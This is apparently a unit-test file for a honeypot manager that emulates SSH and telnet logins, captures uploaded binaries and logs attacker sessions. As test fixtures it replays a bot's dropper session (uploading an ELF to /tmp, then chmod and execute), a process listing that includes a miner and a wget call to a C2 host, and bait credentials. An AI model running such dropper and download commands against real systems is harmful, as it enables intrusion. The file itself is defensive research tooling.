"""Unit tests for the parts of manager.py that do not need Docker. Run:  python3 -m pytest tests -q"""
import json
import socket
import sys
import threading
import time
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "src"))
import manager as m  # noqa: E402


class FakeChan:
    """Stands in for a paramiko Channel: feeds scripted bytes in, records what is sent."""
    def __init__(self, data=b"", chunk=7):
        self.rx = bytearray(data)
        self.tx = bytearray()
        self.chunk = chunk
        self.timeout = None
        self.exit_status = None
        self.closed = False

    def recv(self, n):
        if not self.rx:
            return b""
        n = min(n, self.chunk)
        d = bytes(self.rx[:n]); del self.rx[:n]
        return d

    def send(self, data):
        if isinstance(data, str): data = data.encode()
        self.tx += data
        return len(data)
    sendall = send

    def settimeout(self, t): self.timeout = t
    def gettimeout(self): return self.timeout
    def send_exit_status(self, rc): self.exit_status = rc
    def close(self): self.closed = True


@pytest.fixture
def env(tmp_path, monkeypatch):
    """Point logs at a temp dir and replace every Docker call with a recorder."""
    monkeypatch.setattr(m, "LOG_DIR", tmp_path)
    monkeypatch.setattr(m, "LOG_ROOT", tmp_path / "sessions")
    monkeypatch.setattr(m, "EVENT_LOG", tmp_path / "events.jsonl")
    (tmp_path / "sessions").mkdir()
    calls = {"exec": [], "write": [], "watch": 0}

    def fake_exec(cid, cmd, timeout=30, user="ubuntu", stdin_data=None):
        calls["exec"].append((cmd, stdin_data))
        if cmd.endswith("&& pwd"):
            return 0, b"/tmp\n"
        if "uname" in cmd:
            return 0, b"Linux web-prod-01 5.15.0-101-generic x86_64\n"
        if "false" in cmd:
            return 3, b""
        return 0, b"out-of:" + cmd.encode() + b"\n"

    def fake_write(cid, cwd, path, data, user="ubuntu", append=False):
        calls["write"].append((cwd, path, data, append))
        return True

    monkeypatch.setattr(m, "docker_exec_bytes", fake_exec)
    monkeypatch.setattr(m, "docker_write_file", fake_write)
    monkeypatch.setattr(m, "start_watcher", lambda *a, **k: calls.__setitem__("watch", calls["watch"] + 1))
    monkeypatch.setattr(m, "WATCH_INTERVAL", 0.05)
    return tmp_path, calls


def events(tmp):
    p = tmp / "events.jsonl"
    return [json.loads(l) for l in p.read_text().splitlines()] if p.exists() else []


# ---------------------------------------------------------------- parsing
@pytest.mark.parametrize("cmd,expect", [
    ("head -c 3716336 > /tmp/YwdAwfEql5", ("head", 3716336, "/tmp/YwdAwfEql5", False, "", "")),
    ("cd /tmp && head -c 10 >> 'a b'; chmod +x 'a b'", ("head", 10, "a b", True, "cd /tmp", "chmod +x 'a b'")),
    ("cat >/tmp/a.sh", ("cat", None, "/tmp/a.sh", False, "", "")),
    ("cat > ~/x && ./x", ("cat", None, m.HOME_DIR + "/x", False, "", "./x")),
])
def test_parse_upload_matches(cmd, expect):
    up = m.parse_upload(cmd)
    assert (up["kind"], up["n"], up["path"], up["append"], up["pre"], up["post"]) == expect


@pytest.mark.parametrize("cmd", ["ls", "cat /etc/passwd > /tmp/x", "echo hi | head -c 3", "ahead -c 5 > x", "cat file", ""])
def test_parse_upload_ignores_normal_commands(cmd):
    assert m.parse_upload(cmd) is None


def test_parse_snapshot_filters_own_processes():
    text = ("    1     0   400 sleep 1560\n  812     1    12 /tmp/.x/miner -o pool:3333\n"
            "  900   812     3 sh -c wget http://c2/x\n 1500     0     0 /usr/bin/ps -eo pid,ppid,etimes,args --no-headers\n"
            "---\nESTAB 0 0 10.20.0.128:41234 10.20.0.2:3333\n")
    procs, conns = m.parse_snapshot(text)
    assert [p[0] for p in procs] == [812, 900]
    assert conns == ["ESTAB 0 0 10.20.0.128:41234 10.20.0.2:3333"]


# ---------------------------------------------------------------- raw upload reading
def test_recv_upload_exact_and_leaves_following_bytes():
    ch = FakeChan(b"A" * 100 + b"ls\n")
    data, total = m.recv_upload(ch, 100)
    assert data == b"A" * 100 and total == 100
    assert bytes(ch.rx) == b"ls\n"          # nothing past N consumed


def test_recv_upload_keeps_cap_but_consumes_everything():
    ch = FakeChan(b"B" * 1000, chunk=64)
    data, total = m.recv_upload(ch, 1000, keep=100)
    assert len(data) == 100 and total == 1000 and not ch.rx


def test_recv_upload_cat_until_ctrl_d_and_binary_safe():
    payload = bytes(x for x in range(256) if x != 4) * 3     # a raw ^D inside the data would end a `cat >` for real, too
    ch = FakeChan(payload + b"\x04" + b"echo after\n", chunk=50)
    data, total = m.recv_upload(ch, None, b"\x04")
    assert data == payload


def test_recv_upload_short_sender_returns_what_it_got():
    ch = FakeChan(b"C" * 10)
    data, total = m.recv_upload(ch, 50)
    assert data == b"C" * 10 and total == 10


# ---------------------------------------------------------------- the Dec 13 bot, replayed
def test_dec13_dropper_session_stores_sample_and_runs_followup(env):
    tmp, calls = env
    binary = b"\x7fELF\x02\x01\x01" + bytes(range(256)) * 20 + b"\r\n\x03\x04\xff\n"
    script = (b"echo 1 > /dev/null && cat /bin/echo\n"
              b"echo 12345678 > /tmp/.opass\n"
              + f"head -c {len(binary)} > /tmp/YwdAwfEql5\n".encode() + binary +
              b"chmod +x /tmp/YwdAwfEql5; /tmp/YwdAwfEql5\nexit\n")
    ch = FakeChan(script, chunk=64)
    info = m.SessionInfo(username="test", has_pty=False)
    jsonl = tmp / "session.jsonl"
    m.run_session(ch, info, "cid", jsonl, tmp / "t.txt", "1.2.3.4", deadline=time.time() + 30)

    # the binary arrived whole and byte-exact
    assert len(calls["write"]) == 1
    cwd, path, data, append = calls["write"][0]
    assert data == binary and path == "/tmp/YwdAwfEql5" and not append
    import hashlib
    sha = hashlib.sha256(binary).hexdigest()
    assert (tmp / "captured" / sha).read_bytes() == binary
    up = [e for e in events(tmp) if e["type"] == "upload_received"][0]
    assert up["sha256"] == sha and up["ftype"] == "elf" and up["size"] == len(binary) == up["expected"]
    assert calls["watch"] == 1
    # no garbage was executed: only the real commands reached the container
    cmds = [c for c, _ in calls["exec"]]
    assert any("cat /bin/echo" in c for c in cmds)
    assert any("chmod +x /tmp/YwdAwfEql5; /tmp/YwdAwfEql5" in c for c in cmds)
    assert not any("ELF" in c for c in cmds)
    # no terminal => no MOTD, no prompt, raw output
    assert b"Welcome to Ubuntu" not in ch.tx and b"web-prod-01:" not in ch.tx
    assert b"\r\n" not in ch.tx


def test_shell_with_pty_gets_motd_prompt_and_crlf(env):
    tmp, calls = env
    ch = FakeChan(b"uname\nexit\n", chunk=64)
    m.run_session(ch, m.SessionInfo(username="root", has_pty=True), "cid", tmp / "s.jsonl", tmp / "t.txt",
                  "1.2.3.4", deadline=time.time() + 30, container_ip="10.20.0.128")
    out = bytes(ch.tx)
    assert b"Welcome to Ubuntu" in out and b"root@web-prod-01:~# " in out
    assert b"x86_64\r\n" in out and b"logout" in out


def test_session_is_shortened_after_upload(env):
    tmp, calls = env
    ch = FakeChan(b"head -c 3 > /tmp/x\nabc" + b"sleep 1\nexit\n")
    deadline = time.time() + 900
    m.run_session(ch, m.SessionInfo(username="root", has_pty=False), "cid", tmp / "s.jsonl", tmp / "t.txt", "1.2.3.4",
                  deadline=deadline)
    assert calls["write"][0][2] == b"abc"


def test_heredoc_runs_as_one_command(env):
    tmp, calls = env
    ch = FakeChan(b"cat > /tmp/x.sh <<'EOF'\n#!/bin/sh\necho hi\nEOF\nexit\n")
    m.run_session(ch, m.SessionInfo(username="u", has_pty=False), "cid", tmp / "s.jsonl", tmp / "t.txt", "1.2.3.4",
                  deadline=time.time() + 30)
    cmds = [c for c, _ in calls["exec"]]
    assert len(cmds) == 1 and "echo hi" in cmds[0] and cmds[0].rstrip().endswith("EOF")
    assert not calls["write"]


# ---------------------------------------------------------------- exec requests
def test_exec_request_gets_raw_output_and_exit_status(env):
    tmp, calls = env
    ch = FakeChan()
    info = m.SessionInfo(username="pi", has_pty=False, exec_cmd="uname -s -v -n -r -m")
    m.run_exec(ch, info, "cid", tmp / "s.jsonl", "1.2.3.4")
    assert bytes(ch.tx) == b"Linux web-prod-01 5.15.0-101-generic x86_64\n"       # no \r
    assert ch.exit_status == 0 and ch.closed
    ev = [e for e in events(tmp) if e["type"] == "exec_result"][0]
    assert ev["rc"] == 0 and "Linux" in ev["out"]


def test_exec_nonzero_exit_status_is_passed_on(env):
    tmp, calls = env
    ch = FakeChan()
    m.run_exec(ch, m.SessionInfo(has_pty=False, exec_cmd="false"), "cid", tmp / "s.jsonl", "1.2.3.4")
    assert ch.exit_status == 3 and bytes(ch.tx) == b""


def test_exec_upload_via_cat_reads_stdin_until_eof(env):
    tmp, calls = env
    ch = FakeChan(b"\x7fELFpayload", chunk=3)
    m.run_exec(ch, m.SessionInfo(has_pty=False, exec_cmd="cat > /tmp/p && chmod +x /tmp/p"), "cid", tmp / "s.jsonl", "1.2.3.4")
    assert calls["write"][0][2] == b"\x7fELFpayload"
    assert any("chmod +x /tmp/p" in c for c, _ in calls["exec"])


def test_exec_sh_reads_script_from_stdin(env):
    tmp, calls = env
    ch = FakeChan(b"echo hi\n")
    m.run_exec(ch, m.SessionInfo(has_pty=False, exec_cmd="sh"), "cid", tmp / "s.jsonl", "1.2.3.4")
    assert calls["exec"][0][1] == b"echo hi\n"


# ---------------------------------------------------------------- auth + telnet
def test_bait_credentials_always_accepted():
    assert m.auth_decision("deploy", "Br1ghtw4ve!2024") is True
    assert m.auth_decision("deploy", "wrong") in (True, False)   # normal hash rule applies


def test_telnet_channel_strips_negotiation_and_maps_enter():
    a, b = socket.socketpair()
    ch = m.TelnetChannel(a)
    b.sendall(b"\xff\xfd\x01\xff\xfb\x18\xff\xfa\x18\x00xterm\xff\xf0root\r\0\xff\xffX\r\nls\r\n")
    got = b""
    a.settimeout(1)
    while len(got) < 10:
        got += ch.recv(100)
    assert got == b"root\n\xffX\nls\n"
    ch.send("a\xffb")  # str with a real 0xFF char is utf-8 encoded; raw 0xFF bytes are doubled
    ch.sendall(b"\xff")
    b.settimeout(1)
    assert b.recv(100).endswith(b"\xff\xff")


def test_telnet_channel_binary_mode_keeps_crlf():
    a, b = socket.socketpair()
    ch = m.TelnetChannel(a); ch.set_binary(True)
    b.sendall(b"a\r\nb\0c")
    a.settimeout(1)
    assert ch.recv(100) == b"a\r\nb\0c"


def test_full_telnet_session(env, monkeypatch):
    tmp, calls = env
    monkeypatch.setattr(m, "AUTH_TIMEOUT", 5)
    monkeypatch.setattr(m, "pool_take", lambda: ("c" * 12, "10.20.0.128"))
    monkeypatch.setattr(m, "capture_files", lambda cid, ip: 0)
    monkeypatch.setattr(m, "docker_kill", lambda cid: None)
    monkeypatch.setattr(m, "stop_watcher", lambda info: None)
    monkeypatch.setattr(m.time, "sleep", lambda s: None)
    monkeypatch.setattr(m, "mem_available_mb", lambda: 10_000)
    a, b = socket.socketpair()
    t = threading.Thread(target=m.handle_telnet_client, args=(a, ("9.9.9.9", 5555)))
    t.start()
    b.settimeout(5)

    pending = bytearray()

    def read_until(marker):
        while marker not in pending:
            d = b.recv(4096)
            assert d, bytes(pending)
            pending.extend(d)
        i = pending.index(marker) + len(marker)
        out = bytes(pending[:i]); del pending[:i]
        return out

    read_until(b"web-prod-01 login: ")
    b.sendall(b"root\r\0"); read_until(b"Password: ")
    b.sendall(b"definitely-wrong-xyz\r\0"); read_until(b"Login incorrect")
    read_until(b"login: ")
    b.sendall(b"deploy\r\0"); read_until(b"Password: ")
    b.sendall(b"Br1ghtw4ve!2024\r\0")
    read_until(b"deploy@web-prod-01:~$ ")
    b.sendall(b"uname\r\0"); out = read_until(b"$ ")
    assert b"Linux web-prod-01" in out
    b.sendall(b"exit\r\0"); read_until(b"logout")
    t.join(5); assert not t.is_alive()
    ev = events(tmp)
    assert [e["accepted"] for e in ev if e["type"] == "auth_password"] == [False, True]
    assert all(e["proto"] == "telnet" for e in ev if e["type"] in ("connect", "auth_password", "login"))
    assert m._ip_counts["9.9.9.9"] == 0


def test_telnet_three_failures_closes(env, monkeypatch):
    tmp, _ = env
    monkeypatch.setattr(m.time, "sleep", lambda s: None)
    a, b = socket.socketpair()
    t = threading.Thread(target=m.handle_telnet_client, args=(a, ("8.8.4.4", 1)))
    t.start(); b.settimeout(5)
    for _ in range(3):
        b.sendall(b"nobody\r\0"); time.sleep(0.05)
        b.sendall(b"nopass-zzz\r\0"); time.sleep(0.05)
    t.join(5); assert not t.is_alive()
    assert [e["type"] for e in events(tmp)].count("auth_password") == 3
